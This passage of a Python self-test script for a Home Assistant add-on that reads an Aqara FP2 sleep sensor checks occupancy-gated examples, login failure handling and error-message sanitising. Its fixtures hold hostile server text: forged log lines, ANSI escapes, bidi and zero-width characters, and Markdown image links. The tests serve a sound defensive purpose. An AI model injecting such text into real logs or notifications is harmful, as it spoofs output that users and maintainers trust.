            "README.md legacy Sleep State Codes column drifted from the card's "
            f"PHASES map: {parsed_legacy}"
        )
    if parsed_gated != expected_gated:
        fail(
            "README.md gated Sleep State Codes column drifted from "
            f"published behavior: {parsed_gated}"
        )


def check_sleep_tracking_maps(text: str) -> None:
    phases_block = re.search(r"phases\s*=\s*\{(.*?)\}", text, re.DOTALL)
    if not phases_block:
        fail("examples/sleep_tracking.yaml: could not find the `phases` map")
    phases = _code_label_pairs(phases_block.group(1))
    if phases != INDICATIVE_PHASES:
        fail(f"examples/sleep_tracking.yaml `phases` map drifted: {phases}")

    names_block = re.search(r"names\s*=\s*\{(.*?)\}", text, re.DOTALL)
    if not names_block:
        fail("examples/sleep_tracking.yaml: could not find the `names` map")
    names = _code_label_pairs(names_block.group(1))
    if names != INDICATIVE_PHASES:
        fail(
            "examples/sleep_tracking.yaml `names` must contain only indicative "
            f"codes 3-5: {names}"
        )

    data = yaml.safe_load(text)
    if not isinstance(data, list):
        fail("examples/sleep_tracking.yaml must contain a list of template groups")
    sensor_entries = {}
    binary_sensor_entries = {}
    for group in data:
        if not isinstance(group, dict):
            continue
        for item in group.get("sensor") or []:
            if isinstance(item, dict):
                sensor_entries[item.get("name")] = item
        for item in group.get("binary_sensor") or []:
            if isinstance(item, dict):
                binary_sensor_entries[item.get("name")] = item
    phase = sensor_entries.get("FP2 Sleep Phase")
    now = sensor_entries.get("FP2 Sleep Now")
    asleep = binary_sensor_entries.get("FP2 Asleep")
    if not all(isinstance(item, dict) for item in [phase, now, asleep]):
        fail(
            "examples/sleep_tracking.yaml must define FP2 Sleep Phase, "
            "FP2 Sleep Now, and FP2 Asleep"
        )

    phase_state = phase.get("state", "")
    now_state = now.get("state", "")
    asleep_state = asleep.get("state", "")
    for name, template in [
        ("FP2 Sleep Phase", phase_state),
        ("FP2 Sleep Now", now_state),
    ]:
        if "occupancy == 'off'" not in template or "occupancy == 'on'" not in template:
            fail(f"examples/sleep_tracking.yaml {name} is not occupancy-gated")
        if "In bed — stage unknown" not in template:
            fail(
                f"examples/sleep_tracking.yaml {name} must not assign codes "
                "0-2 an occupied stage"
            )
    if "occupancy == 'on' and code in [3, 4, 5]" not in now_state:
        fail(
            "examples/sleep_tracking.yaml FP2 Sleep Now must gate indicative "
            "stages and vitals on occupancy"
        )
    if "occupancy == 'on' and code in [3, 4, 5]" not in asleep_state:
        fail(
            "examples/sleep_tracking.yaml FP2 Asleep must require occupancy "
            "and an indicative code 3-5"
        )

    for name, item in [
        ("FP2 Sleep Phase", phase),
        ("FP2 Sleep Now", now),
        ("FP2 Asleep", asleep),
    ]:
        state = item.get("state", "")
        availability = item.get("availability", "")
        if normalize_template(state) != EXPECTED_SLEEP_TEMPLATE_STATES[name]:
            fail(
                f"examples/sleep_tracking.yaml {name} state drifted from the "
                "fail-closed occupancy contract"
            )
        if normalize_template(availability) != EXPECTED_SLEEP_TEMPLATE_AVAILABILITY:
            fail(
                f"examples/sleep_tracking.yaml {name} availability drifted "
                "from the fail-closed occupancy contract"
            )
        combined = f"{state}\n{availability}"
        if f"states('{OCCUPANCY_ENTITY}')" not in combined:
            fail(f"examples/sleep_tracking.yaml {name} uses no independent gate")
        if (
            "occupancy in ['on', 'off']" not in availability
            or "occupancy == 'off'" not in availability
        ):
            fail(f"examples/sleep_tracking.yaml {name} does not fail closed")


def check_dashboard_maps(text: str) -> None:
    dashboard = yaml.safe_load(text)
    if not isinstance(dashboard, list):
        fail("examples/dashboard-sleep.yaml must contain a list of views")

    now_sections = []
    for view in dashboard:
        if not isinstance(view, dict):
            continue
        for section in view.get("sections") or []:
            if not isinstance(section, dict):
                continue
            cards = section.get("cards") or []
            if any(
                isinstance(card, dict)
                and card.get("type") == "heading"
                and card.get("heading") == "Now"
                for card in cards
            ):
                now_sections.append(cards)

    if len(now_sections) != 1:
        fail("examples/dashboard-sleep.yaml must contain exactly one `Now` section")
    now_cards = [
        card
        for card in now_sections[0]
        if isinstance(card, dict) and card.get("type") != "heading"
    ]
    if [card.get("type") for card in now_cards] != ["custom:sleepradar-card"]:
        fail(
            "examples/dashboard-sleep.yaml `Now` must contain exactly one "
            "custom:sleepradar-card and no duplicate live cards"
        )
    bed_occupancy = now_cards[0].get("bed_occupancy")
    if bed_occupancy != {
        "entity": OCCUPANCY_ENTITY,
        "occupied_states": ["on"],
    }:
        fail(
            "examples/dashboard-sleep.yaml live card must use the neutral "
            f"fail-closed occupancy gate {OCCUPANCY_ENTITY}"
        )

    apex = re.search(r"const phases\s*=\s*\{([^}]*)\}", text)
    if not apex:
        fail("examples/dashboard-sleep.yaml: could not find the ApexCharts phases map")
    apex_map = _code_label_pairs(apex.group(1))
    if apex_map != INDICATIVE_DASHBOARD_PHASES:
        fail(
            "examples/dashboard-sleep.yaml ApexCharts map must contain only "
            f"indicative codes 3-5: {apex_map}"
        )
    if "Number(x) < 3" not in text:
        fail(
            "examples/dashboard-sleep.yaml must render unverified codes 0-2 "
            "as historical gaps"
        )


def check_automation_gates(text: str) -> None:
    automations = yaml.safe_load(text)
    if not isinstance(automations, list) or not automations:
        fail("examples/automations.yaml must contain a non-empty list")
    for automation in automations:
        if not isinstance(automation, dict):
            fail("examples/automations.yaml entries must be mappings")
        serialized = json.dumps(automation, sort_keys=True)
        uses_asleep_helper = "binary_sensor.fp2_asleep" in serialized
        uses_phase_helper = "sensor.fp2_sleep_phase" in serialized
        # An automation that only watches the diagnostic entity is not acting
        # on sleep data, so the occupancy gate has nothing to arbitrate. The
        # exemption is narrow on purpose: touch any sleep signal, raw sensor or
        # template helper, and the gate applies again, so this cannot be used
        # to smuggle in an ungated sleep automation.
        #
        # Matched on entity-id *suffix*, not on the default node id: a custom
        # mqtt_node_id (sensor.bedroom_fp2_sleep_state) is still sleep data,
        # and an earlier version of this check let that through.
        watches_diagnostics = "_connection_problem" in serialized
        without_diagnostics = serialized.replace("_connection_problem", "")
        touches_sleep_data = (
            uses_asleep_helper
            or uses_phase_helper
            or any(suffix in without_diagnostics for suffix in SLEEP_DATA_SUFFIXES)
        )
        if watches_diagnostics and not touches_sleep_data:
            continue
        if not (uses_asleep_helper or uses_phase_helper):
            fail(
                "examples/automations.yaml automation does not use an "
                "occupancy-gated helper"
            )
        if uses_phase_helper:
            if "Deep sleep (indicative)" not in serialized:
                fail(
                    "examples/automations.yaml phase automation must use an "
                    "indicative stage label"
                )
            if OCCUPANCY_ENTITY not in serialized:
                fail(
                    "examples/automations.yaml phase automation must include "
                    "an independent occupancy condition"
                )


def check_examples_readme_gate_contract(text: str) -> None:
    normalized = re.sub(r"\s+", " ", text)
    required = [
        OCCUPANCY_ENTITY,
        "must not be derived from",
        "fail closed",
        "Codes 0–2 never assert an in-bed stage",
        "codes 3–5 are indicative",
        "sensor-reported",
    ]
    missing = [fragment for fragment in required if fragment not in normalized]
    if missing:
        fail(
            "examples/README.md occupancy/evidence contract is missing: "
            + ", ".join(missing)
        )


def check_recorder_entities(text: str, expected_entity_ids, diagnostic_entity_id) -> None:
    data = yaml.safe_load(text) or {}
    entities = set((data.get("include") or {}).get("entities") or [])
    # The diagnostic entity is recorded alongside the vitals so a past outage
    # still comes with a reason after the retained state has moved on.
    expected = set(expected_entity_ids) | {diagnostic_entity_id}
    if entities != expected:
        fail(
            "examples/recorder.yaml include list drifted from the published "
            f"entities. expected {sorted(expected)}, got {sorted(entities)}"
        )


def validate_phase_semantics() -> None:
    check_card_phase_semantics((ROOT / "card/sleepradar-card.js").read_text())
    check_readme_phase_table((ROOT / "README.md").read_text())
    check_sleep_tracking_maps((ROOT / "examples/sleep_tracking.yaml").read_text())
    check_dashboard_maps((ROOT / "examples/dashboard-sleep.yaml").read_text())
    check_automation_gates((ROOT / "examples/automations.yaml").read_text())
    check_examples_readme_gate_contract((ROOT / "examples/README.md").read_text())


def check_login_failure_falls_through_to_retry_loop() -> None:
    install_import_stubs()
    module_path = ROOT / "aqara_fp2_sleep/aqara_fp2_sleep_poller.py"
    spec = importlib.util.spec_from_file_location("poller_login_self_test", module_path)
    if spec is None or spec.loader is None:
        fail("could not load poller module for login failure self-test")
    module = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(module)

    events = []

    class FakeClient:
        def publish(self, *args, **kwargs):
            events.append(("publish", args, kwargs))

        def loop_stop(self):
            events.append(("loop_stop",))

        def disconnect(self):
            events.append(("disconnect",))

    class FakeAqara:
        def __init__(self, area):
            events.append(("aqara", area))

        def login(self):
            events.append(("login",))
            return False

        def res_query(self, did, options):
            events.append(("res_query", did, tuple(options)))
            return {"code": 401, "message": "bad credentials"}

    def fake_sleep(seconds):
        events.append(("sleep", seconds))
        module._running = False
        return False

    module.make_mqtt = lambda: FakeClient()
    module.publish_discovery = lambda client: events.append(("discovery",))
    module.Aqara = FakeAqara
    module.interruptible_sleep = fake_sleep
    module.log = lambda level, msg: events.append(("log", level, msg))
    module.USER = "user"
    module.PASSWORD = "password"
    module.SUBJECT = "did"
    module._running = True

    try:
        module.main()
    except SystemExit as exc:
        fail(f"startup login failure must not exit immediately: {exc}")

    # The log level matters here. This path keeps running and recovers on its
    # own once the cause is gone, so "fatal" told users to expect a
    # crash that never came, and buried the one line that names the fix.
    hints = [
        event
        for event in events
        if event[0] == "log" and "Aqara login failed at startup" in event[2]
    ]
    if not hints:
        fail("startup login failure did not log the startup hint")
    if any(event[1] == "fatal" for event in hints):
        fail(
            "startup login failure must not log at fatal: the process keeps "
            "running and retries"
        )
    if not any(event[1] == "error" for event in hints):
        fail("startup login failure must log the startup hint at error level")
    # The cause ends the line, so its technical details come last.
    _kind, startup_cause = module.describe_login_failure({})
    if not any(event[2].endswith(startup_cause) for event in hints):
        fail(f"the startup hint must end with the cause: {hints}")
    if not any(event[0] == "res_query" for event in events):
        fail("startup login failure did not fall through to the retry poll loop")
    # A login the user has to fix is published as a problem, not only logged.
    # That is what the diagnostic entity is for.
    if not any(
        event[0] == "publish" and event[1] and event[1][0] == module.PROBLEM_STATE_TOPIC
        and event[1][1] == "ON"
        for event in events
    ):
        fail("a rejected login did not publish ON to the problem topic")


def check_failure_classification() -> None:
    module = load_poller_module("poller_failure_classification")

    if not module.is_transient_code(-1):
        fail("code -1 (socket/DNS/timeout) must be transient")
    for code in (429, 500, 503):
        if not module.is_transient_code(code):
            fail(f"HTTP {code} must be transient")
    if module.is_transient_code(module.AQARA_CODE_INVALID_SIGN):
        fail("code 106 is Aqara saying no; it must not be transient")

    kind, cause = module.describe_login_failure(
        {"code": -1, "message": "URLError: <urlopen error [Errno -3] Try again>"}
    )
    if kind != "transient":
        fail(f"URLError must classify as transient, got {kind}")
    if "Configuration" in cause:
        fail(f"a network failure must not send users to their options: {cause}")

    # 106 is "Invalid sign" (Aqara's error table, and the reply's msgDetails):
    # Aqara rejected SleepRadar's request signature, which neither the password
    # nor the region can fix. The message names the region the request went to
    # and the way out: update SleepRadar, or report it when already current.
    invalid_sign = {
        "code": 106,
        "message": "Request failed. Please try again.",
        "msgDetails": "Invalid sign",
    }
    for login_ok, request in ((False, "sign-in"), (True, "the sensor query")):
        kind, cause = module.describe_failure(invalid_sign, login_ok, area="USA")
        if kind != "permanent":
            fail(f"code 106 must classify as permanent, got {kind}")
        if "USA" not in cause or "aqara_area" in cause or "subject_id" in cause:
            fail(
                "code 106 must name the region and must not send users to "
                f"aqara_area or subject_id: {cause}"
            )
        if "update SleepRadar" not in cause or module.ISSUES_URL not in cause:
            fail(f"code 106 must say to update SleepRadar and where to report it: {cause}")
        if request not in cause:
            fail(f"code 106 must name the failed request ({request}): {cause}")
        if invalid_sign["message"] not in cause:
            fail(f"code 106 must carry Aqara's own text in its technical details: {cause}")
    if module.ISSUES_URL != "https://github.com/florianhorner/ha-fp2-sleep/issues":
        fail(f"ISSUES_URL must point at this repository's issue tracker: {module.ISSUES_URL}")

    # 108 right after a fresh sign-in: another sign-in ended the session.
    _kind, cause = module.describe_failure(
        {"code": 108, "message": "Token has expired"}, True, area="USA"
    )
    if "same Aqara account" not in cause or "subject_id" in cause:
        fail(
            "a 108 after a fresh sign-in must point at another sign-in on the "
            f"same account, not at subject_id: {cause}"
        )

    # 755 after a good sign-in: wrong region or wrong sensor. The region named
    # is the one passed in, never the module default (which reads AQARA_AREA).
    _kind, cause = module.describe_failure(
        {"code": 755, "message": "You do not have permission to perform the operation."},
        True,
        area="KR",
    )
    if "KR" not in cause or "aqara_area" not in cause or "subject_id" not in cause:
        fail(
            "a 755 after sign-in must name the region, aqara_area and "
            f"subject_id: {cause}"
        )
    if module.ISSUES_URL not in cause:
        fail(f"a 755 after sign-in must say where to report it when both are right: {cause}")

    # Any other rejection on a good session points at the sensor.
    _kind, cause = module.describe_failure({"code": 999, "message": "no"}, True, area="USA")
    if "subject_id" not in cause:
        fail(f"a rejected query on a good session must point at subject_id: {cause}")

    # Rejections the options can fix say where to fix them and to restart.
    for res, login_ok in (
        ({"code": 810, "message": "Password incorrect"}, False),
        ({"code": 755, "message": "no"}, True),
        ({"code": 999, "message": "no"}, True),
    ):
        _kind, cause = module.describe_failure(res, login_ok, area="USA")
        if (
            "Settings > Apps > SleepRadar > Configuration" not in cause
            or "restart the app" not in cause
        ):
            fail(f"a fixable rejection must name the Configuration step and the restart: {cause}")

    # A rejected sign-in names the options that can fix it.
    _kind, cause = module.describe_failure(
        {"code": 810, "message": "Password incorrect"}, False, area="USA"
    )
    for needle in ("aqara_username", "aqara_password", "aqara_area (USA)"):
        if needle not in cause:
            fail(f"a rejected sign-in must name {needle}: {cause}")

    # Rejections wait for a person. Their kind decides the grace window and the
    # sign-in backoff, so a text-only check would miss a flipped kind.
    for res, login_ok in (
        ({"code": 108, "message": "m"}, True),
        ({"code": 755, "message": "m"}, True),
        ({"code": 999, "message": "m"}, True),
        ({"code": 810, "message": "m"}, False),
    ):
        kind, _cause = module.describe_failure(res, login_ok, area="USA")
        if kind != "permanent":
            fail(f"code {res['code']} (login_ok={login_ok}) must be permanent, got {kind}")

    # A reply without a code says so, instead of printing "code None".
    _kind, cause = module.describe_failure({}, False, area="USA")
    if "None" in cause or "Aqara returned no error code" not in cause:
        fail(f"a reply without a code must say so, not print None: {cause}")

    # Aqara's msgDetails names the real cause; it travels with the message,
    # once, whatever the types.
    for res, want in (
        ({"message": "Request failed.", "msgDetails": "Invalid sign"}, "Request failed. (Invalid sign)"),
        ({"message": "m"}, "m"),
        ({"message": "m", "msgDetails": "m"}, "m"),
        ({"message": "m", "msgDetails": ""}, "m"),
        ({}, "no message returned"),
    ):
        text = module.aqara_error_text(res)
        if text != want:
            fail(f"aqara_error_text({res}) must be {want!r}, got {text!r}")
    # Capped at 200 characters, and a long generic message must not push out
    # the detail that names the real cause.
    if module.ERROR_TEXT_LIMIT != 200:
        fail(f"Aqara's error text must be capped at 200 characters, not {module.ERROR_TEXT_LIMIT}")
    long_message = "Request failed. " * 30
    for res in (
        {"message": long_message},
        {"message": "m", "msgDetails": "x" * 500},
        {"message": long_message, "msgDetails": "y" * 500},
        {"message": None, "msgDetails": {"nested": 1}},
        {"message": ["a"], "msgDetails": 7},
    ):
        text = module.aqara_error_text(res)
        if not isinstance(text, str) or len(text) > 200:
            fail(f"Aqara's error text must be a string of at most 200 characters: {text!r}")
    if "Invalid sign" not in module.aqara_error_text(
        {"message": long_message, "msgDetails": "Invalid sign"}
    ):
        fail("a long message must not push msgDetails out of Aqara's error text")
    # The text reaches the log, the cause attribute and a Markdown notification:
    # every control, invisible format and Markdown link, image or HTML
    # character becomes a space, and ordinary text passes unchanged.
    stripped = [
        chr(point)
        for point in (
            0x00, 0x1F, 0x7F, 0x9F, 0xAD, 0x61C, 0x200B, 0x200F, 0x2028,
            0x2029, 0x202E, 0x2060, 0x2066, 0x2069, 0xFEFF, 0xE0041, 0xD800,
            0xE000, 0x0378,
        )
    ] + list("[]()<>!`*~\\")
    for char in stripped:
        if module.plain_text(f"a{char}b") != "a b":
            fail(f"plain_text must turn U+{ord(char):04X} into a space")
    for text in (
        "Request failed. Please try again.",
        "Zugriff verweigert: Ger\u00e4t",
        "\u041e\u0448\u0438\u0431\u043a\u0430",
        "\uc11c\uba85 \uc624\ub958",
        "\u7b7e\u540d\u65e0\u6548",
        "a:b/c-d",
        "CERTIFICATE_VERIFY_FAILED",
        "internal__identifier",
    ):
        if module.plain_text(text) != text:
            fail(f"plain_text must leave ordinary text unchanged: {text!r}")
    for text, want in (
        ("**retry now**", "retry now"),
        ("_retry now_", "retry now"),
        ("__retry now__", "retry now"),
        ("___retry now___", "retry now"),
        ("Aqara says __retry now__.", "Aqara says retry now ."),
        ("__CERTIFICATE_VERIFY_FAILED__", "CERTIFICATE_VERIFY_FAILED"),
        ("~~not needed~~", "not needed"),
    ):
        if module.plain_text(text) != want:
            fail(f"plain_text must drop Markdown emphasis: {text!r} gave {module.plain_text(text)!r}")
    text = module.aqara_error_text(
        {
            "message": "a\n[info] Aqara login OK\x1b[0m",
            "msgDetails": "![t](https://example.invalid/t.png)",
        }
    )
    if any(char in text for char in "\n\r\x1b[]!"):
        fail(f"Aqara's error text must be one line of plain text: {text!r}")
    # The reply's code comes from the server too.
    if module.code_text("9\n[error] fake\x1b[0m") != "9 error fake 0m" or module.code_text(106) != "106":
        fail("the reply's code must be shown as plain text unless it is an int")
    if len(module.code_text("x" * 100)) > 20 or len(module.code_text(10**200)) > 20:
        fail("the reply's code must be capped at 20 characters, whatever its type")
    # 108 means another sign-in ended a session; a failed sign-in had none.
    _kind, cause = module.describe_failure({"code": 108, "message": "m"}, False, area="USA")
    if "right after it signed in" in cause:
        fail(f"a 108 at sign-in must not claim a session was ended: {cause}")
    if "Invalid sign" not in module.describe_poll_failure(invalid_sign):
        fail("the poll failure description must carry msgDetails")
    # The poll-failure log line describes an unreadable reply by its shape and
    # never quotes it: the reply can carry the sensor's id and readings.
    for res in (
        {"code": 0, "result": {"subjectId": "lumi1.0123456789ab"}},
        {"subjectId": "lumi1.0123456789ab"},
        {"lumi1.0123456789ab": {"sleep_state": 4}},
    ):
        if "lumi1." in module.describe_poll_failure(res):
            fail(f"the poll failure description must not quote the reply: {module.describe_poll_failure(res)}")

    # A gateway error page carries no usable Aqara code. Its HTTP status stands
    # in, so a 504 reads as "no answer" instead of a rejected sign-in, while an
    # error reply with a real Aqara code keeps it.
    gateway = load_poller_module("poller_gateway_reply")
    for status, body, want in (
        (504, b'{"message": "Endpoint request timed out"}', 504),
        (503, b'{"code": null, "message": "unavailable"}', 503),
        (429, b'{"code": "THROTTLED"}', 429),
        (502, b"<html>Bad Gateway</html>", 502),
        (502, b'"Bad Gateway"', 502),
        (504, b"[]", 504),
        (503, b"null", 503),
        (400, b'{"code": 106, "message": "Request failed."}', 106),
    ):

        def http_error(req, timeout=30, status=status, body=body):
            raise urllib.error.HTTPError(req.full_url, status, "error", {}, io.BytesIO(body))

        gateway.urllib = types.SimpleNamespace(
            request=types.SimpleNamespace(Request=urllib.request.Request, urlopen=http_error),
            error=urllib.error,
        )
        res = gateway.Aqara("USA")._post("/app/v1.0/lumi/user/login", {})
        if res.get("code") != want:
            fail(f"an HTTP {status} reply must carry code {want}, got {res}")
        if want == status and gateway.describe_login_failure(res)[0] != "transient":
            fail(f"an HTTP {status} without an Aqara code must read as transient: {res}")

    # A 2xx reply that is valid JSON but not an object would reach the
    # callers' .get() and end the poll loop. It reads as no answer instead,
    # while a real object passes through unchanged.
    class Reply(io.BytesIO):
        def __enter__(self):
            return self

        def __exit__(self, *exc):
            return False

    for body, want in (
        (b"[]", None),
        (b"null", None),
        (b'"ok"', None),
        (b"3", None),
        (b'{"code": 0, "result": []}', {"code": 0, "result": []}),
    ):
        gateway.urllib = types.SimpleNamespace(
            request=types.SimpleNamespace(
                Request=urllib.request.Request,
                urlopen=lambda req, timeout=30, body=body: Reply(body),
            ),
            error=urllib.error,
        )
        res = gateway.Aqara("USA")._post("/app/v1.0/lumi/res/query", {})
        if want is not None:
            if res != want:
                fail(f"a 2xx JSON object must pass through unchanged, got {res!r}")
            continue
        if not isinstance(res, dict) or res.get("code") != -1:
            fail(f"a 2xx reply of {body!r} must read as code -1, got {res!r}")
        if gateway.describe_login_failure(res)[0] != "transient":
            fail(f"a 2xx reply of {body!r} must read as transient: {res}")

    # Code 0 without a usable session is not a sign-in. It used to raise
    # KeyError out of login() and stop the app.
    signin = load_poller_module("poller_signin_reply_shape")
    logged = []
    signin.log = lambda level, msg: logged.append(msg)
    partial = "partial-session-token"
    for reply in (
        {"code": 0},
        {"code": 0, "result": []},
        {"code": 0, "result": {"token": partial}},
        {"code": 0, "result": {"token": "", "userId": "u"}},
    ):
        signin.Aqara._post = lambda self, path, body, reply=reply: reply
        client = signin.Aqara("USA")
        try:
            signed_in = client.login()
        except Exception as exc:  # noqa: BLE001 - any raise stops the app
            fail(f"a sign-in reply of {reply!r} must not raise, got {exc!r}")
        if signed_in or client.token is not None:
            fail(f"a sign-in reply of {reply!r} must not count as signed in")
        kind, cause = signin.describe_login_failure(signin.last_error(client))
        if kind != "transient":
            fail(f"a sign-in reply of {reply!r} must read as transient: {cause}")
        # The reply can hold a partial session token. It must not be kept or
        # logged: last_error feeds the cause users paste into reports.
        if partial in json.dumps(signin.last_error(client)) or any(partial in msg for msg in logged):
            fail(f"a sign-in reply's partial token must not be kept or logged: {reply!r}")

    # code 0 means Aqara answered; we just could not read the payload. Calling
    # that a rejected sign-in suspends polling for up to 30 minutes and tells
    # the user their credentials are wrong when they are not.
    for login_ok in (True, False):
        kind, cause = module.describe_failure({"code": 0, "result": {"x": 1}}, login_ok)
        if kind != "transient":
            fail(
                f"code 0 with an unreadable payload must be transient "
                f"(login_ok={login_ok}), got {kind}: {cause}"
            )
        if "sign-in" in cause or "subject_id" in cause:
            fail(f"code 0 must not be described as an auth failure: {cause}")
        # The message asks users to report it, so it describes the reply's
        # shape and never quotes the reply, which can carry the sensor's id.
        if "{" in cause or '"x"' in cause:
            fail(f"code 0 must describe the reply, not quote it: {cause}")


def area_row_fingerprint(area, row) -> str:
    preimage = f"{area}|{row['server']}|{row['appid']}|{row['appkey']}"
    return hashlib.sha256(preimage.encode()).hexdigest()


def check_area_signing_pairs(areas=None) -> None:
    """Every AREAS row (server, app id and key) must match its pinned
    fingerprint.

    Nothing at runtime can tell a wrong row from an Aqara-side change, so the
    table is pinned, and any edit fails here until its fingerprint is updated,
    which is the prompt to check the row against its live host.
    """
    if areas is None:
        areas = load_poller_module("poller_area_pairs").AREAS
    for area, row in areas.items():
        if not isinstance(row, dict) or not all(
            isinstance(row.get(field), str) and row.get(field)
            for field in ("server", "appid", "appkey")
        ):
            fail(
                f"AREAS[{area!r}] is malformed: every region needs non-empty "
                "server, appid and appkey strings"
            )
        pinned = AREA_ROW_FINGERPRINTS.get(area)
        if pinned is None:
            fail(
                f"AREAS[{area!r}] has no pinned fingerprint. Check the row "
                "against its live host, then add it to AREA_ROW_FINGERPRINTS"
            )
        if area_row_fingerprint(area, row) != pinned:
            fail(
                f"AREAS[{area!r}] changed: the row no longer matches its "
                "pinned fingerprint. Check the new row against its live host, "
                "then update AREA_ROW_FINGERPRINTS"
            )
    missing = sorted(set(AREA_ROW_FINGERPRINTS) - set(areas))
    if missing:
        fail(f"AREAS lost region(s) {missing}; drop their fingerprints only if that is intended")


MESSAGE_ORDER_FIXTURES = (
    {"code": -1, "message": "URLError: <urlopen error [Errno -3] Try again>"},
    {"code": 0, "result": {"x": 1}},
    {"code": 106, "message": "Request failed. Please try again.", "msgDetails": "Invalid sign"},
    {"code": 108, "message": "Token has expired"},
    {"code": 429, "message": "Too Many Requests"},
    {"code": 755, "message": "You do not have permission to perform the operation."},
    {"code": 810, "message": "Password incorrect"},
    {"code": 999, "message": "unknown"},
    {},
)


HOSTILE_TEXT = (
    "x\n[error] fake line\x1b[31m ![i](https://example.invalid/i.png) <b>x</b> "
    "\u202e\u200b *_` " + "z" * 500
)
RAW_SERVER_TEXT = ("\n", "\r", "\x1b", "![", "](", "<b>", "\u202e", "\u200b", "z" * 201)
SWEEP_MESSAGE = "Aqara says no."
SWEEP_DETAILS = "detail Q"
# Causes the options cannot fix must not send users to the options: 106 and
# a 108 after a good sign-in are not credential problems (issue #40), and a
# transient or unreadable reply clears on its own.
OPTION_WORDS = ("aqara_username", "aqara_password", "aqara_area", "subject_id", "Settings > Apps")
# Codes that mean "Aqara did not answer", pinned here rather than read from
# the poller, so the table cannot shrink unnoticed.
WAITING_CODES = (0, -1, 429, 500, 502, 503, 504)


def message_order_cases():
    """The fixtures above, every code from -1 to 999 plus a few larger ones,
    with and without msgDetails, and replies carrying hostile text, so a new
    branch is covered without a hand-added fixture."""
    yield from MESSAGE_ORDER_FIXTURES
    for code in [*range(-1, 1000), 1000, 1001, 4001, 10001]:
        yield {"code": code, "message": SWEEP_MESSAGE}
        yield {"code": code, "message": SWEEP_MESSAGE, "msgDetails": SWEEP_DETAILS}
    for code in (-1, 0, 106, 108, 429, 755, 810, 999, None, "9\n[error] fake\x1b[0m"):
        yield {"code": code, "message": HOSTILE_TEXT, "msgDetails": HOSTILE_TEXT}


def check_message_order(describe=None) -> None:
    """Every failure message reads: what happened, what to do, then the
    technical details. A message that names its code or any longer number
    before the technical part, leaves the code out of it, says too little, or
    carries raw server text fails.

    Calls the message function for every case above, signed in and not, so a
    new branch that breaks the contract fails here instead of reaching a user.
    """
    module = None
    if describe is None:
        module = load_poller_module("poller_message_order")
        describe = module.describe_failure
    for res in message_order_cases():
        code = res.get("code")
        for login_ok in (False, True):
            kind, cause = describe(res, login_ok, area="USA")
            label = f"code {code!r} (login_ok={login_ok})"
            if "What to do:" not in cause or "Technical details:" not in cause:
                fail(
                    f"{label}: a message needs a 'What to do:' and a "
                    f"'Technical details:' part: {cause}"
                )
            todo_at = cause.index("What to do:")
            technical_at = cause.index("Technical details:")
            if not 0 < todo_at < technical_at:
                fail(
                    f"{label}: a message must open with what happened, then "
                    f"say what to do, then give the technical details: {cause}"
                )
            plain_part = cause[:technical_at]
            own_code = isinstance(code, int) and re.search(
                rf"(?<!\w){re.escape(str(code))}(?!\w)", plain_part
            )
            if own_code or re.search(r"\b\d{3,}\b", plain_part):
                fail(f"{label}: the message names a number before its technical details: {cause}")
            if isinstance(code, int) and str(code) not in cause[technical_at:]:
                fail(f"{label}: the technical details must carry the code: {cause}")
            if "None" in cause or ".." in cause or not cause.endswith("."):
                fail(f"{label}: the message is malformed: {cause}")
            if any(raw in cause for raw in RAW_SERVER_TEXT):
                fail(f"{label}: the message carries raw server text: {cause!r}")
            opening = cause[:todo_at].strip()
            todo = cause[todo_at + len("What to do:"):technical_at].strip()
            if len(opening.split()) < 4 or len(todo.split()) < 2:
                fail(f"{label}: a message must say in words what happened and what to do: {cause}")
            options_cannot_fix = (
                code in WAITING_CODES
                or code == 106
                or (code == 108 and login_ok)
            )
            if options_cannot_fix and any(word in cause for word in OPTION_WORDS):
                fail(f"{label}: the options cannot fix this, so it must not send users there: {cause}")
            if module is not None:
                expected = "transient" if code in WAITING_CODES else "permanent"
                if kind != expected:
                    fail(f"{label}: must be {expected}, got {kind}: {cause}")
                technical = cause[technical_at:]
                if res.get("message") == SWEEP_MESSAGE and code not in (0, None) and (
                    "Aqara says no" not in technical
                    or ("msgDetails" in res and SWEEP_DETAILS not in technical)
                ):
                    fail(f"{label}: the technical details must carry Aqara's own text: {cause}")


def check_readme_login_messages(readme=None) -> None:
    """Every quoted message under README "Login Fails" opens a message the app
    can send, and every message the app can send has an entry there. The
    notification links to that section for every cause."""
    if readme is None:
        readme = (ROOT / "README.md").read_text(encoding="utf-8")
    if "\n### Login Fails\n" not in readme:
        fail("README must keep the '### Login Fails' heading the notification links to (#login-fails)")
    section = readme.split("\n### Login Fails\n", 1)[1].split("\n### ", 1)[0]
    # Hidden text does not count: GitHub shows neither comments nor the
    # inside of a code fence as an entry.
    section = re.sub(r"<!--.*?-->|```.*?```", "", section, flags=re.DOTALL)
    quoted = [
        " ".join(quote.split()).replace("\u2026", "USA")
        for quote in re.findall(r'\*\*"(.+?)"\*\*', section, re.DOTALL)
    ]
    module = load_poller_module("poller_readme_messages")
    openings = {
        cause[: cause.index(" What to do:")]
        for res in message_order_cases()
        for login_ok in (False, True)
        for cause in (module.describe_failure(res, login_ok, area="USA")[1],)
    }

    def opens(quote, opening):
        # A whole sentence of the opening, never a fragment of one.
        return quote.endswith(".") and (opening == quote or opening.startswith(quote + " "))

    for quote in quoted:
        if not any(opens(quote, opening) for opening in openings):
            fail(f"README Login Fails quotes a message the app does not send: {quote!r}")
    for opening in sorted(openings):
        if not any(opens(quote, opening) for quote in quoted):
            fail(f"README Login Fails has no entry for this message: {opening}")


def check_notification_frame() -> None:
    """The notification shows the cause and adds no instruction of its own."""
    module = load_poller_module("poller_notification_frame")
    sent = []
    module.call_core_service = lambda domain, service, payload: sent.append(payload) or True
    module.log = lambda level, msg: None
    _kind, cause = module.describe_login_failure({"code": 106, "message": "x"}, area="USA")
    module.notify_problem(cause)
    if not sent:
        fail("notify_problem did not call the notification service")
    message = sent[-1].get("message", "")
    if not message.startswith(cause):
        fail(f"the notification must open with the cause verbatim: {message}")
    frame = message[len(cause):]
    expected_frame = (
        "\n\nSensors stay unavailable until this is resolved.\n\n"
        "[Troubleshooting](https://github.com/florianhorner/ha-fp2-sleep#login-fails)"
    )
    if frame != expected_frame:
        fail(
            "the notification frame changed. It must add no instruction of its "
            f"own, since some causes cannot be fixed in the options: {frame!r}"
        )


def check_aqara_detail_logged() -> None:
    """Aqara's msgDetails must reach the log lines users paste into reports."""
    module = load_poller_module("poller_detail_logged")
    logged = []
    module.log = lambda level, msg: logged.append((level, msg))
    module.Aqara._post = lambda self, path, body: {
        "code": 106,
        "message": "Request failed.\n[error] forged line",
